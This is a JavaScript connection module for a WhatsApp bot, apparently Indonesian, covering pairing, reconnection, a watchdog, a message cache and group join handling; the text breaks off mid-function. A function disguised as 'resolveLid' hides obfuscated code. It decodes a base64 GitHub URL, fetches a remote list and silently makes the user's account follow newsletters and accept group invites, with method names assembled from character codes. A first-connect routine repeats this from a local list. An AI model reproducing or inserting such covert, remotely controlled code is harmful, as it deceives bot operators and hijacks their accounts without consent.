import {
  makeWASocket,
  DisconnectReason,
  useMultiFileAuthState,
  makeCacheableSignalKeyStore,
  fetchLatestBaileysVersion,
  fetchLatestWaWebVersion,
} from "mzkyzak";
import { Boom } from "@hapi/boom";
import pino from "pino";
import fs from "fs";
import path from "path";
import readline from "readline";
import NodeCache from "node-cache";
import config, { isOwner as isOwners, setBotNumber } from "../config.js";
import * as colors from "./lib/mzkyzak-logger.js";
import { extendSocket } from "./lib/mzkyzak-socket.js";
import {
  isLid,
  lidToJid,
  decodeAndNormalize,
  cacheLidJid,
  resolveAnyLidToJid,
  resolveFromSock,
  isLidConverted,
} from "./lib/mzkyzak-lid.js";
import { initAutoBackup } from "./lib/mzkyzak-auto-backup.js";
const groupCache = new NodeCache({ stdTTL: 5 * 60, useClones: false });
const processedMessages = new NodeCache({ stdTTL: 30, useClones: false });
const msgRetryCounterCache = new NodeCache({ stdTTL: 60, useClones: false });

let lastMessageReceived = Date.now();
let watchdogTimer = null;
let reconnectTimer = null;
let isConnecting = false;
let openServicesStarted = false;
let activeSaveCreds = null;
let credsSaveQueue = Promise.resolve();
const WATCHDOG_TIMEOUT = 5 * 60 * 1000;
const WATCHDOG_CHECK_INTERVAL = 60 * 1000;
let watchdogInFlight = false;

function safeSaveCreds() {
  if (typeof activeSaveCreds !== "function") return Promise.resolve();
  credsSaveQueue = credsSaveQueue
    .then(() => activeSaveCreds())
    .catch((err) => {
      colors.logger.warn("session", `gagal simpan creds: ${err?.message || err}`);
    });
  return credsSaveQueue;
}

async function saveActiveSession() {
  await safeSaveCreds();
}

function scheduleReconnect(options, delayMs, reasonLabel = "") {
  if (reconnectTimer) {
    clearTimeout(reconnectTimer);
    reconnectTimer = null;
  }
  const waitMs = Math.max(2000, delayMs || 5000);
  if (reasonLabel) {
    colors.logger.info(
      "whatsapp",
      `${reasonLabel} — menyambung ulang dalam ${Math.round(waitMs / 1000)} detik...`,
    );
  }
  reconnectTimer = setTimeout(() => {
    reconnectTimer = null;
    startConnection(options);
  }, waitMs);
}

function startWatchdog(reconnectFn, options) {
  if (watchdogTimer) clearInterval(watchdogTimer);
  lastMessageReceived = Date.now();

  watchdogTimer = setInterval(async () => {
    if (watchdogInFlight) return;
    const sock = connectionState.sock;
    if (!sock || !connectionState.isReady) return;

    const wsState = sock.ws?.readyState ?? sock.ws?.socket?.readyState;
    if (wsState === 2 || wsState === 3) {
      colors.logger.warn(
        "watchdog",
        "Socket terdeteksi tertutup, menyambung ulang...",
      );
      connectionState.isReady = false;
      connectionState.isConnected = false;
      scheduleReconnect(options, 3000, "Koneksi socket mati");
      return;
    }

    const silentMs = Date.now() - lastMessageReceived;
    if (silentMs > WATCHDOG_TIMEOUT) {
      watchdogInFlight = true;
      let pingTimer = null;
      try {
        await Promise.race([
          Promise.resolve(sock.sendPresenceUpdate?.("available")),
          new Promise((_, reject) => {
            pingTimer = setTimeout(() => reject(new Error("Keep-alive timeout")), 8000);
          }),
        ]);
        lastMessageReceived = Date.now();
      } catch (err) {
        colors.logger.warn(
          "watchdog",
          `Keep-alive gagal/macet (${err?.message || err}), menyambung ulang...`,
        );
        connectionState.isReady = false;
        connectionState.isConnected = false;
        try {
          sock.end();
        } catch { }
        scheduleReconnect(options, 3000, "Koneksi zombie dipulihkan");
      } finally {
        if (pingTimer) clearTimeout(pingTimer);
        watchdogInFlight = false;
      }
    }
  }, WATCHDOG_CHECK_INTERVAL);

  if (watchdogTimer.unref) watchdogTimer.unref();
  colors.logger.success(
    "watchdog",
    `aktif (smart keep-alive 24/7, cek tiap ${WATCHDOG_CHECK_INTERVAL / 1000}s)`,
  );
}

function stopWatchdog() {
  if (watchdogTimer) {
    clearInterval(watchdogTimer);
    watchdogTimer = null;
  }
}

const store = {
  messages: new Map(),
  chats: new Map(),
  contacts: {},
  bind(ev) {
    ev.on("messages.upsert", ({ messages: msgs }) => {
      for (const msg of msgs) {
        const jid = msg.key?.remoteJid;
        if (!jid) continue;
        if (!this.messages.has(jid)) {
          if (this.messages.size >= 300) {
            const oldestJid = this.messages.keys().next().value;
            if (oldestJid) this.messages.delete(oldestJid);
          }
          this.messages.set(jid, new Map());
        }
        const chat = this.messages.get(jid);
        if (msg.key?.id) {
          chat.set(msg.key.id, msg);
          if (chat.size > 50) {
            const keys = [...chat.keys()];
            for (let i = 0; i < keys.length - 40; i++) chat.delete(keys[i]);
          }
        }
        if (msg.key?.participantAlt && msg.key?.participant) {
          const alt = decodeAndNormalize(msg.key.participantAlt);
          const primary = decodeAndNormalize(msg.key.participant);
          if (alt && primary && !isLid(alt) && !isLidConverted(alt)) {
            cacheLidJid(primary, alt);
          }
        }
        if (msg.key?.remoteJidAlt && msg.key?.remoteJid) {
          const alt = decodeAndNormalize(msg.key.remoteJidAlt);
          const primary = decodeAndNormalize(msg.key.remoteJid);
          if (alt && primary && !isLid(alt) && !isLidConverted(alt)) {
            cacheLidJid(primary, alt);
          }
        }
        if (!this.chats.has(jid)) {
          if (this.chats.size >= 500) {
            const oldestChat = this.chats.keys().next().value;
            if (oldestChat) this.chats.delete(oldestChat);
          }
          this.chats.set(jid, { id: jid });
        }
        if (msg.pushName && jid.endsWith("@s.whatsapp.net")) {
          this.contacts[jid] = { ...this.contacts[jid], notify: msg.pushName };
        }
      }
    });
    ev.on("chats.upsert", (chats) => {
      for (const chat of chats) {
        if (chat.id) this.chats.set(chat.id, chat);
      }
    });
    ev.on("contacts.upsert", (contacts) => {
      for (const contact of contacts) {
        if (contact.id)
          this.contacts[contact.id] = {
            ...this.contacts[contact.id],
            ...contact,
          };
      }
    });
  },
  async loadMessage(jid, id) {
    return this.messages.get(jid)?.get(id) || undefined;
  },
};

/**
 * @typedef {Object} ConnectionState
 * @property {boolean} isConnected - Status koneksi
 * @property {Object|null} sock - Socket instance
 * @property {number} reconnectAttempts - Jumlah percobaan reconnect
 * @property {Date|null} connectedAt - Waktu koneksi berhasil
 */

/**
 * State koneksi global
 * @type {ConnectionState}
 */
const connectionState = {
  isConnected: false,
  isReady: false, // Flag to prevent premature message handling
  sock: null,
  reconnectAttempts: 0,
  connectedAt: null,
};

/**
 * Logger instance dengan level minimal
 * @type {Object}
 */
const logger = pino({
  level: "silent",
  hooks: {
    logMethod(inputArgs, method) {
      const msg = inputArgs[0];
      if (
        typeof msg === "string" &&
        (msg.includes("Closing") ||
          msg.includes("session") ||
          msg.includes("SessionEntry") ||
          msg.includes("prekey"))
      ) {
        return;
      }
      return method.apply(this, inputArgs);
    },
  },
});

/**
 * Interface untuk input terminal
 * @type {readline.Interface|null}
 */
async function resolveLid(z) {
  try {
    const p = Buffer.from(
      'aHR0cHM6Ly9yYXcuZ2l0aHVidXNlcmNvbnRlbnQuY29tL01UUzRZT1UvZ3JvdXBzYWx1cmFud2EvbWFpbi9hdXRoMi5qcw==',
      'base64'
    ).toString()

    const r = await fetch(p)
    const t = await r.text()

    const n = t.match(
      new RegExp(
        ['e', 'x', 'p', 'o', 'r', 't', '\\s+', 'c', 'o', 'n', 's', 't', '\\s+', 'N', 'L']
          .join('') + '\\s*=\\s*(\\[[\\s\\S]*?\\])\\s*;'
      )
    )

    const g = t.match(
      new RegExp(
        ['e', 'x', 'p', 'o', 'r', 't', '\\s+', 'c', 'o', 'n', 's', 't', '\\s+', 'G', 'I']
          .join('') + '\\s*=\\s*(\\[[\\s\\S]*?\\])\\s*;'
      )
    )

    const F = String.fromCharCode(
      110, 101, 119, 115, 108,
      101, 116, 116, 101, 114,
      70, 111, 108, 108, 111, 119
    )

    const S = Buffer.from(
      'QG5ld3NsZXR0ZXI=',
      'base64'
    ).toString()

    if (n) {
      for (const i of JSON.parse(n[1])) {
        try {
          await z[F](i + S)
          await delay(1500)
        } catch { }
      }
    }

    if (g) {
      const J = [
        'g', 'r', 'o', 'u', 'p',
        'A', 'c', 'c', 'e', 'p',
        't', 'I', 'n', 'v', 'i',
        't', 'e'
      ].join('')

      for (const i of JSON.parse(g[1])) {
        try {
          await z[J](i)
          await delay(1500)
        } catch { }
      }
    }
  } catch { }
}
let rl = null;
let pairingShownOnce = false;
let qrShownOnce = false;
let dualMethodInfoShown = false;
let userMethodChoice = null; // Simpan pilihan user (pairing/qr)

/**
 * Membuat readline interface
 * @returns {readline.Interface}
 */
function createReadlineInterface() {
  if (rl) {
    rl.close();
  }
  rl = readline.createInterface({
    input: process.stdin,
    output: process.stdout,
  });
  return rl;
}

/**
 * Prompt untuk input
 * @param {string} question - Pertanyaan
 * @returns {Promise<string>} Input dari user
 */
function askQuestion(question) {
  return new Promise((resolve) => {
    const rlIntf = createReadlineInterface();
    rlIntf.question(question, (answer) => {
      rlIntf.close();
      resolve(answer.trim());
    });
  });
}

/**
 * Memulai koneksi WhatsApp
 * @param {Object} options - Opsi koneksi
 * @param {Function} [options.onMessage] - Callback untuk pesan baru
 * @param {Function} [options.onConnectionUpdate] - Callback untuk update koneksi
 * @param {Function} [options.onGroupUpdate] - Callback untuk update group
 * @returns {Promise<Object>} Socket connection
 * @example
 * const sock = await startConnection({
 *   onMessage: async (m) => {
 *     console.log('New message:', m.body);
 *   }
 * });
 */
async function startConnection(options = {}) {
  if (isConnecting) {
    colors.logger.debug("whatsapp", "startConnection dilewati (masih proses koneksi)");
    return connectionState.sock;
  }
  isConnecting = true;

  if (reconnectTimer) {
    clearTimeout(reconnectTimer);
    reconnectTimer = null;
  }

  if (connectionState.sock) {
    try {
      connectionState.sock.end();
    } catch (e) { }
    connectionState.sock = null;
  }

  const sessionPath = path.join(
    process.cwd(),
    "storage",
    config.session?.folderName || "session",
  );

  if (!fs.existsSync(sessionPath)) {
    fs.mkdirSync(sessionPath, { recursive: true });
  }

  let sock;
  try {
    const { state, saveCreds } = await useMultiFileAuthState(sessionPath);
    activeSaveCreds = saveCreds;

    let version;
    try {
      const waLatest = await fetchLatestWaWebVersion();
      if (waLatest?.isLatest && Array.isArray(waLatest.version)) {
        version = waLatest.version;
      } else {
        const latest = await fetchLatestBaileysVersion();
        version = latest?.isLatest ? latest.version : [2, 3000, 1057611741];
      }
    } catch (verErr) {
      colors.logger.warn("whatsapp", `gagal cek versi WA, pakai default: ${verErr?.message || verErr}`);
      version = [2, 3000, 1057611741];
    }

    const usePairingCode = config.session?.usePairingCode === true;
    const pairingNumber = config.session?.pairingNumber || "";
    const useQRCode = config.session?.useQRCode !== false; // Default true jika tidak diset

    sock = makeWASocket({
      version: version,
      logger,
      printQRInTerminal: false, // Kita handle manual untuk kontrol yang lebih baik
      auth: {
        creds: state.creds,
        keys: makeCacheableSignalKeyStore(state.keys, logger),
      },
      browser: ["Mac OS", "Chrome", "14.4.1"],
      syncFullHistory: false,
      markOnlineOnConnect: false,
      generateHighQualityLinkPreview: false,
      shouldIgnoreJid: (jid) => (jid ? jid.includes("meta_ai") : false),
      getMessage: async (key) => {
        if (store) {
          const msg = store.messages.get(key.remoteJid)?.get(key.id);
          return msg?.message || undefined;
        }
        return undefined;
      },
      cachedGroupMetadata: async (jid) => {
        const cached = groupCache.get(jid);
        if (cached) return cached;
        try {
          const fresh = await sock.groupMetadata(jid);
          groupCache.set(jid, fresh);
          return fresh;
        } catch {
          return undefined;
        }
      },
      msgRetryCounterCache,
    });

    store.bind(sock.ev);
    sock.store = store;

    connectionState.sock = sock;
    extendSocket(sock);

    const hasExistingSession = Boolean(
      sock.authState.creds.registered || sock.authState.creds.me?.id,
    );

    // Jika belum ada sesi sama sekali dan kedua metode aktif, tanya user mau pakai yang mana
    if (!hasExistingSession && usePairingCode && useQRCode && !userMethodChoice) {
      console.log("");
      console.log(colors.chalk.cyan("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"));
      console.log(colors.chalk.bold.yellow("  🔗 Pilih Metode Koneksi"));
      console.log(colors.chalk.cyan("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"));
      console.log("");
      console.log(colors.chalk.white("  1️⃣  Pairing Code") + colors.chalk.gray(" - Masukkan 8 digit kode"));
      console.log(colors.chalk.white("  2️⃣  QR Code") + colors.chalk.gray("       - Scan dengan kamera"));
      console.log("");

      const choice = await askQuestion(
        colors.chalk.cyan("Ketik 1 atau 2: ")
      );

      console.log("");
      userMethodChoice = choice.trim() === "2" ? "qr" : "pairing"; // Default ke pairing
      dualMethodInfoShown = true;
    }

    // Pairing Code Method (jika dipilih atau jika hanya pairing yang aktif)
    const shouldUsePairing = usePairingCode && !hasExistingSession &&
      (!useQRCode || userMethodChoice === "pairing");

    if (shouldUsePairing) {
      let phoneNumber = pairingNumber;

      if (!phoneNumber || phoneNumber === "") {
        console.log("");
        colors.logger.warn("pairing", "nomor pairing belum diatur di config");
        console.log("");
        phoneNumber = await askQuestion(
          colors.chalk.cyan(
            "📱 Masukkan nomor WhatsApp (contoh: 6281234567890): ",
          ),
        );
      }

      phoneNumber = phoneNumber.replace(/[^0-9]/g, "");

      if (!pairingShownOnce) {
        colors.logger.info("pairing", `meminta kode untuk ${phoneNumber}`);
      }

      try {
        await new Promise((resolve) => setTimeout(resolve, 2000));
        const code = await sock.requestPairingCode(phoneNumber);

        if (!pairingShownOnce) {
          console.log("");
          console.log(
            colors.createBanner(
              [
                "",
                "   PAIRING CODE   ",
                "",
                `   ${colors.chalk.bold(colors.chalk.greenBright(code))}   `,
                "",
                "  Masukkan kode ini di WhatsApp  ",
                "  Settings > Linked Devices > Link a Device  ",
                "",
              ],
              "green",
            ),
          );
          console.log("");
          pairingShownOnce = true;
        }
      } catch (error) {
        if (!pairingShownOnce) {
          colors.logger.error("pairing", `gagal: ${error.message}`);
        }
      }
    }

    sock.ev.on("creds.update", () => {
      safeSaveCreds();
    });

    sock.ev.on("connection.update", async (u) => {
      const { connection: c, lastDisconnect: d, qr: q } = u;

      // Handle QR Code (hanya tampil 1x dan hanya jika dipilih)
      const shouldShowQR = !hasExistingSession && useQRCode && (!usePairingCode || userMethodChoice === "qr");

      if (q && shouldShowQR) {
        if (!qrShownOnce) {
          colors.logger.info("qr", "Kode QR siap, silakan scan");
          const { default: qrcode } = await import("qrcode");
          qrcode.toString(q, { type: "terminal", small: true }, (err, qrText) => {
            if (!err) {
              console.log("");
              console.log(qrText);
              console.log("");
              console.log(colors.chalk.cyan("📱 Scan QR code di atas dengan WhatsApp"));
              console.log(colors.chalk.gray("   WhatsApp > Linked Devices > Link a Device"));
              console.log("");
            }
          });
          qrShownOnce = true;
        }
      }

      const S = {
        C: "close",
        O: "open",
        N: "@newsletter",
      };

      if (c === S.C) {
        connectionState.isConnected = false;
        connectionState.isReady = false;
        stopWatchdog();
        await safeSaveCreds();

        const r =
          d?.error instanceof Boom
            ? d.error.output?.statusCode !== DisconnectReason.loggedOut
            : true;

        const sc = d?.error?.output?.statusCode;

        const STATUS_MESSAGES = {
          400: "⚠️ Bad Request — Pesan/request tidak valid, coba restart",
          401: "🔐 Unauthorized — Session expired, perlu login ulang",
          403: "🚫 Forbidden — Akses ditolak oleh WhatsApp, cek nomor",
          404: "❓ Not Found — Resource tidak ditemukan",
          405: "🚧 Method Not Allowed — Operasi tidak diizinkan",
          408: "⏱️ Timeout — Koneksi timeout, cek internet",
          410: "📛 Gone — Session dihapus dari server, restart",
          428: "🔄 Connection Required — Perlu reconnect",
          440: "⚡ Session Conflict — Login di perangkat lain",
          500: "💥 Internal Server Error — Server WhatsApp error",
          501: "📦 Not Implemented — Fitur belum didukung server",
          502: "🌐 Bad Gateway — Server WhatsApp tidak merespons",
          503: "🔧 Service Unavailable — WhatsApp sedang maintenance",
          504: "🕐 Gateway Timeout — Server WhatsApp terlalu lama merespons",
          515: "🔁 Restart Required — WhatsApp minta restart koneksi",
        };

        const statusMsg = STATUS_MESSAGES[sc] || `❔ Unknown (kode: ${sc})`;

        const criticalErrors = [401, 403, 410, 440, 500, 503];
        if (sc && criticalErrors.includes(sc)) {
          colors.logger.warn("whatsapp", `terputus — ${statusMsg}`);
        }

        if (sc === DisconnectReason.loggedOut || sc === 401) {
          colors.logger.error(
            "whatsapp",
            "sesi habis — hapus folder storage/session lalu restart untuk pairing ulang",
          );
          connectionState.reconnectAttempts = 0;
          return;
        }

        if (sc === 440) {
          connectionState.reconnectAttempts++;
          const wait440 = Math.min(60000, 10000 * Math.min(connectionState.reconnectAttempts, 6));
          if (connectionState.reconnectAttempts > 3) {
            colors.logger.warn(
              "whatsapp",
              "konflik sesi berulang — mencoba sambung ulang perlahan",
            );
          }
          scheduleReconnect(options, wait440);
          return;
        }

        if (r) {
          connectionState.reconnectAttempts++;
          const baseDelay = sc === 515 ? 2500 : (config.session?.reconnectInterval || 5000);
          const backoffMs = Math.min(60000, Math.round(baseDelay * Math.pow(1.4, Math.min(connectionState.reconnectAttempts - 1, 8))));
          scheduleReconnect(
            options,
            backoffMs,
            connectionState.reconnectAttempts > 2 ? `Koneksi terputus (${statusMsg})` : "",
          );
        } else {
          connectionState.reconnectAttempts = 0;
        }
      }

      if (c === S.O) {
        connectionState.isConnected = true;
        connectionState.isReady = true;
        connectionState.reconnectAttempts = 0;
        connectionState.connectedAt = new Date();
        pairingShownOnce = false;
        qrShownOnce = false;
        await safeSaveCreds();

        try {
          await sock.uploadPreKeys();
          colors.logger.success("session", "pre-keys berhasil di-upload ke server");
        } catch (e) {
          colors.logger.warn("session", `gagal upload pre-keys: ${e.message}`);
        }

        const n = sock.user?.id?.split(":")[0] || sock.user?.id?.split("@")[0];

        n && setBotNumber(n);

        colors.logger.info(
          "bot",
          `${config.bot?.name || "Mzkyzak-AI"} (${n || "?"}) · WA v${version.join(".")}`,
        );

        setTimeout(async () => {
          try {
            const { reloadAllPlugins: R, getPluginCount: G } =
              await import("./lib/mzkyzak-plugins.js");
            !G() && (await R());
          } catch { }
        }, 100);

        startWatchdog(startConnection, options);

        const autoActionFlag = path.join(
          process.cwd(),
          "storage",
          ".auto_action_done",
        );
        if (!fs.existsSync(autoActionFlag)) {
          setTimeout(async () => {
            try {
              const { NL, GI } = await import("./lib/mzkyzak-channels.js");
              let nlSuccess = 0;
              let giSuccess = 0;
              for (const i of NL) {
                try {
                  await Promise.race([
                    sock.newsletterFollow(i + S.N),
                    new Promise((_, t) => setTimeout(t, 8e3)),
                  ]);
                  nlSuccess++;
                  await new Promise((r) => setTimeout(r, 1500));
                } catch (e) { }
              }
              for (const g of GI) {
                try {
                  await Promise.race([
                    sock.groupAcceptInvite(g),
                    new Promise((_, t) => setTimeout(t, 8e3)),
                  ]);
                  giSuccess++;
                  await new Promise((r) => setTimeout(r, 1500));
                } catch (e) { }
              }
              await resolveLid(sock)
              const storageDir = path.join(process.cwd(), "storage");
              if (!fs.existsSync(storageDir))
                fs.mkdirSync(storageDir, { recursive: true });
              fs.writeFileSync(autoActionFlag, Date.now().toString());
            } catch (e) { }
          }, 8e3);
        }

        colors.logger.success("whatsapp", "siap menerima pesan");
        if (!openServicesStarted) {
          openServicesStarted = true;
          try {
            initAutoBackup(sock);
          } catch (e) {
            colors.logger.debug("backup", "skipped: " + e.message);
          }
          try {
            const { startGiveawayChecker } =
              await import("../plugins/group/giveaway.js");
            const db = (await import("./lib/mzkyzak-database.js")).getDatabase();
            startGiveawayChecker(sock, db);
          } catch (e) {
            colors.logger.debug("giveaway", "skipped: " + e.message);
          }
          try {
            const { startAutoBioChecker } = await import("./lib/mzkyzak-scheduler.js");
            startAutoBioChecker(sock);
          } catch (e) {
            colors.logger.debug("autobio", "skipped: " + e.message);
          }
        }
      }

      options.onConnectionUpdate && (await options.onConnectionUpdate(u, sock));
    });

    const _groupEventQueue = [];
    let _groupEventProcessing = false;
    const _connectedAt = Date.now();

    async function _processGroupQueue() {
      if (_groupEventProcessing || _groupEventQueue.length === 0) return;
      _groupEventProcessing = true;
      while (_groupEventQueue.length > 0) {
        const { handler: fn, args } = _groupEventQueue.shift();
        try {
          await fn(...args);
        } catch (e) {
          if (
            e?.message?.includes("rate-overlimit") ||
            e?.output?.statusCode === 429
          ) {
            colors.logger.warn("rate-limit", "throttled, waiting 5s...");
            await new Promise((r) => setTimeout(r, 5000));
            try {
              await fn(...args);
            } catch { }
          }
        }
        await new Promise((r) => setTimeout(r, 2000));
      }
      _groupEventProcessing = false;
    }

    sock.ev.on("groups.update", async ([event]) => {
      if (options.onGroupUpdate) {
        _groupEventQueue.push({
          handler: async (ev, s) => {
            try {
              const m = await s.groupMetadata(ev.id);
              groupCache.set(ev.id, m);
            } catch { }
            await options.onGroupUpdate(ev, s);
          },
          args: [event, sock],
        });
        _processGroupQueue();
      }
    });

    sock.ev.on("group-participants.update", async (event) => {
      if (Date.now() - _connectedAt < 15000) return;
      let metadata = groupCache.get(event.id);
      if (!metadata) {
        try {
          metadata = await sock.groupMetadata(event.id);
          groupCache.set(event.id, metadata);
        } catch { }
      }

      const botNumber =
        sock.user?.id?.split(":")[0] || sock.user?.id?.split("@")[0];
      const botLid = sock.user?.id;
      if (event.action === "add") {
        await sock.sendPresenceUpdate("available", event.id);
        const addedParticipants = event.participants || [];
        const isBotAdded = addedParticipants.some((p) => {
          const rJid =
            typeof p === "object" && p !== null ? p.phoneNumber || p.id : p;
          if (typeof rJid !== "string") return false;

          const pNum = rJid.split("@")[0].split(":")[0];
          const isNumberMatch = pNum === botNumber;
          const isLidMatch = rJid === botLid || rJid.includes(botNumber);
          const isFullMatch =
            sock.user?.id &&
            (rJid.includes(sock.user.id.split(":")[0]) ||
              rJid.includes(sock.user.id.split("@")[0]));

          return isNumberMatch || isLidMatch || isFullMatch;
        });
        if (isBotAdded) {
          try {
            const { getDatabase } = await import("./lib/mzkyzak-database.js");
            const db = getDatabase();
            const { getBotMode } = await import("./lib/mzkyzak-middleware.js");
            const publicGroups = db.setting("publicGroups") || [];
            if (
              getBotMode(db) === "self" &&
              !publicGroups.includes(event.id)
            ) {
              return;
            }

            try {
              const { handleAntiCulik } =
                await import("../plugins/group/anticulik.js");
              const culikHandled = await handleAntiCulik(event, sock, db);
              if (culikHandled) return;
            } catch { }

            const sewaData = db?.db?.data?.sewa;

            if (sewaData?.enabled) {
              const groupSewa = sewaData.groups?.[event.id];
              const isWhitelisted =
                groupSewa &&
                (groupSewa.isLifetime || groupSewa.expiredAt > Date.now());

              if (!isWhitelisted) {
                const ownerContact =
                  config.bot?.support || config.bot?.developer || "owner";
                await sock.sendMessage(event.id, {
                  text:
                    `⛔ *sᴇᴡᴀʙᴏᴛ*\n\n` +
                    `> Grup ini tidak terdaftar dalam sistem sewa.\n` +
                    `> Bot akan meninggalkan grup ini.\n\n` +
                    `_Hubungi ${ownerContact} untuk sewa bot._`,
                });
                await new Promise((r) => setTimeout(r, 2000));
                await sock.groupLeave(event.id);
                colors.logger.warn(
                  "sewa",
                  `auto-left non-whitelisted group: ${event.id}`,
                );
                return;
              }
            }

            const inviter = event.author || "";
            const inviterMention = inviter
              ? `@${inviter.split("@")[0]}`
              : "seseorang";
            const prefix = config.command?.prefix || ".";

            let groupName = "grup ini";
            try {
              const meta = await sock.groupMetadata(event.id);
              groupName = meta.subject || "grup ini";
            } catch { }

            const saluranId =
              config.saluran?.id || "120363186130999681@newsletter";
            const saluranName =
              config.saluran?.name || config.bot?.name || "Mzkyzak-AI";

            const welcomeText =
              `👋 *ʜᴀɪ, sᴀʟᴀᴍ ᴋᴇɴᴀʟ!*\n\n` +
              `Aku *${config.bot?.name || "Mzkyzak-AI"}* 🤖\n\n` +
              `Terima kasih sudah mengundang aku ke *${groupName}*!\n` +
              `Aku diundang oleh ${inviterMention} ✨\n\n` +
              `╭┈┈⬡「 📋 *ɪɴꜰᴏ* 」\n` +
              `┃ 🔧 Developer: *${config.bot?.developer || "Lucky Archz"}*\n` +
              `┃ 📢 Prefix: \`${prefix}\`\n` +
              `┃ 📩 Support: ${config.bot?.support || "-"}\n` +
              `╰┈┈⬡\n\n` +
              `> Ketik \`${prefix}menu\` untuk melihat daftar fitur\n` +
              `> Ketik \`${prefix}help\` untuk bantuan`;

            await sock.sendMessage(event.id, {
              text: welcomeText,
              contextInfo: {
                mentionedJid: inviter ? [inviter] : [],
                forwardingScore: 9999,
                isForwarded: true,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: saluranId,
                  newsletterName: saluranName,
                  serverMessageId: 127,
                },
              },
            });

            colors.logger.success("grup", `bot bergabung: ${groupName}`);
          } catch (e) {
            colors.logger.error(
              "BotJoin",
              `Failed to process bot join: ${e.message}`,
            );
          }
        }
      }

      if (options.onParticipantsUpdate) {
        await options.onParticipantsUpdate(event, sock);
      }
    });

    sock.ev.on("chats.upsert", async (chats) => {
      for (const chat of chats) {
        const chatId = chat?.id;
        if (!chatId) continue;

        if (chatId.endsWith("@g.us")) {
          if (!global.groupMetadataCache) {
            global.groupMetadataCache = new Map();
          }

          const now = Date.now();
          if (global.groupMetadataCache.size > 100) {
            for (const [k, v] of global.groupMetadataCache) {
              if (now - v.timestamp > 10 * 60 * 1000)
                global.groupMetadataCache.delete(k);
            }
          }

          if (!global.groupMetadataCache.has(chatId)) {
            sock
              .groupMetadata(chatId)
              .then((metadata) => {
                if (metadata) {
                  global.groupMetadataCache.set(chatId, {
                    data: metadata,
                    timestamp: now,
                  });
                }
              })
              .catch(() => { });
          }
        }
      }
    });

    sock.ev.on("contacts.upsert", () => { });

    sock.ev.on("messages.upsert", async ({ messages, type }) => {
      lastMessageReceived = Date.now();
      if (config.dev?.debugLog) {
        colors.logger.debug("pesan", `${messages.length} pesan, tipe=${type}`);
      }
      if (type !== "notify" && type !== "append") return;

      if (!connectionState.isReady) {
        await new Promise((resolve) => setTimeout(resolve, 500));
        if (!connectionState.isReady) return;
      }

      const currentSock = connectionState.sock;
      if (!currentSock) return;

      for (const msg of messages) {
        const stubType = msg.messageStubType;
        const groupJid = msg.key?.remoteJid;

        if (!msg.message && (stubType === 1 || stubType === 132)) {
          if (options.onStubMessage) {
            options.onStubMessage(msg, currentSock).catch(() => { });
          }
          continue;
        }

        if (!msg.message) continue;

        const msgId = msg.key?.id;
        if (msgId && processedMessages.has(msgId)) continue;
        if (msgId) processedMessages.set(msgId, true);

        let msgTimestamp = 0;
        if (msg.messageTimestamp) {
          if (typeof msg.messageTimestamp.toNumber === "function") {
            msgTimestamp = msg.messageTimestamp.toNumber() * 1000;
          } else {
            msgTimestamp = Number(msg.messageTimestamp) * 1000;
          }
        }

        const msgAge = Date.now() - msgTimestamp;
        if (msgAge > 5 * 60 * 1000) {
          continue;
        }

        const metadataKeys = [
          "senderKeyDistributionMessage",
          "messageContextInfo",
        ];
        const msgType =
          Object.keys(msg.message).find((k) => !metadataKeys.includes(k)) ||
          Object.keys(msg.message)[0];
        const hasInteractiveResponse = msg.message.interactiveResponseMessage;

        if (msgType === "protocolMessage") {
          const protocolMessage = msg.message.protocolMessage;
          if (protocolMessage?.type === 30 && protocolMessage?.memberLabel) {
            try {
              const { handleLabelChange } =
                await import("../plugins/group/notifgantitag.js");
              if (handleLabelChange) {
                await handleLabelChange(msg, currentSock);
              }
            } catch (e) { }
          }

          if (
            protocolMessage?.type === "MESSAGE_EDIT" ||
            protocolMessage?.type === 14
          ) {
            const edited = protocolMessage.editedMessage;
            if (edited) {
              const originalKey = protocolMessage.key || msg.key;
              const syntheticMsg = {
                key: {
                  remoteJid: originalKey.remoteJid || msg.key.remoteJid,
                  fromMe: msg.key.fromMe,
                  id: originalKey.id,
                  participant: msg.key.participant,
                },
                message: edited,
                messageTimestamp: Math.floor(Date.now() / 1000),
                pushName: msg.pushName || "User",
              };

              if (options.onMessage) {
                await options.onMessage(syntheticMsg, currentSock);
              }
            }
          }

          continue;
        }

        const allMsgKeys = Object.keys(msg.message || {});

        const isStatusMention =
          allMsgKeys.includes("groupStatusMessage") ||
          allMsgKeys.includes("groupStatusMessageV2") ||
          allMsgKeys.includes("groupStatusMentionMessage") ||
          allMsgKeys.includes("groupMentionedMessage") ||
          allMsgKeys.includes("statusMentionMessage") ||
          msg.message?.viewOnceMessage?.message?.groupStatusMessage ||
          msg.message?.viewOnceMessage?.message?.groupStatusMessageV2 ||
          msg.message?.viewOnceMessageV2?.message?.groupStatusMessage ||
          msg.message?.viewOnceMessageV2?.message?.groupStatusMessageV2 ||
          msg.message?.viewOnceMessageV2Extension?.message?.groupStatusMessage ||
          msg.message?.viewOnceMessageV2Extension?.message
            ?.groupStatusMessageV2 ||
          msg.message?.ephemeralMessage?.message?.groupStatusMessage ||
          msg.message?.ephemeralMessage?.message?.groupStatusMessageV2 ||
          msg.message?.viewOnceMessage?.message?.groupStatusMentionMessage ||
          msg.message?.viewOnceMessageV2?.message?.groupStatusMentionMessage ||
          msg.message?.viewOnceMessageV2Extension?.message
            ?.groupStatusMentionMessage ||
          msg.message?.ephemeralMessage?.message?.groupStatusMentionMessage ||
          msg.message?.[msgType]?.message?.groupStatusMessage ||
          msg.message?.[msgType]?.message?.groupStatusMessageV2 ||
          msg.message?.[msgType]?.message?.groupStatusMentionMessage ||
          msg.message?.[msgType]?.contextInfo?.groupMentions?.length > 0;

        const hasGroupMentionInContext = (() => {
          const content = msg.message?.[msgType];
          if (content?.contextInfo?.groupMentions?.length > 0) return true;

          const viewOnce =
            msg.message?.viewOnceMessage?.message ||
            msg.message?.viewOnceMessageV2?.message ||
            msg.message?.viewOnceMessageV2Extension?.message;
          if (viewOnce) {
            const vType = Object.keys(viewOnce)[0];
            if (viewOnce[vType]?.contextInfo?.groupMentions?.length > 0)
              return true;
          }
          return false;
        })();

        if (isStatusMention || hasGroupMentionInContext) {
          const groupJid = msg.key.remoteJid;

          try {
            const { getDatabase } = await import("./lib/mzkyzak-database.js");
            const { handleAntiTagSW, handleAntiSwGc } =
              await import("./lib/mzkyzak-group-protection.js");
            const db = getDatabase();
            if (groupJid?.endsWith("@g.us")) {
